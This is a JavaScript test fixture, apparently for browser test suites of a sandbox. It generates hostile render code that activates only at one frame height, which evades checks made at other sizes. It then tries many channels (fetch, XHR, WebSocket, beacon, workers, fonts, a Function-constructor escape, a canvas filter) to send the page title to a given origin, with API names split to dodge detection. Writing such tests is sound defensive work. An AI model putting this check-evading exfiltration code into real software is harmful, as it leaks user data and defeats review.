/** Title code that `titleCodeProblem` lets through and that tries every way out it can, for the real-browser suites. Browser-safe. */

/** Quiet unless the frame is `height` tall, like code written to pass a check made at another size. Runs `then` last. */
export const escapingTitleCode = (origin, { height, then = '' }) => `function render(ctx, env) {
  if (env.height === ${height}) {
    const scope = self, to = (way) => '${origin}/' + way + '?' + encodeURIComponent(env.title), quiet = (value) => value && value.catch && value.catch(() => {});
    const tries = [
      () => { ctx.canvas.ownerDocument.defaultView.location.href = to('navigate'); },
      () => { scope.location.href = to('location'); },
      () => scope['op' + 'en'](to('open')),
      () => scope['fet' + 'ch'](to('get'), { mode: 'no-cors' }),
      () => { const request = new scope['XMLHttp' + 'Request'](); request.open('GET', to('xhr'), false); request.send(); },
      () => scope['im' + 'portScripts'](to('scripts')),
      () => import/**/(to('module')),
      () => new scope['Web' + 'Socket'](to('socket').replace('http', 'ws')),
      () => new scope['Event' + 'Source'](to('events')),
      () => new scope['Work' + 'er'](to('worker')),
      () => new scope['Font' + 'Face']('Out', 'url(' + to('font') + ')').load(),
      () => scope.navigator.sendBeacon(to('beacon')),
      () => ctx.fillText.constructor('return this')()['fet' + 'ch'](to('constructed'), { mode: 'no-cors' }),
      () => { ctx.canvas['on' + 'error'] = null; ctx.filter = 'url(' + to('filter') + '#f)'; ctx.fillRect(0, 0, 1, 1); ctx.filter = 'none'; },
    ];
    for (const attempt of tries) try { quiet(attempt()); } catch {}
  }
  ${then}
}`;
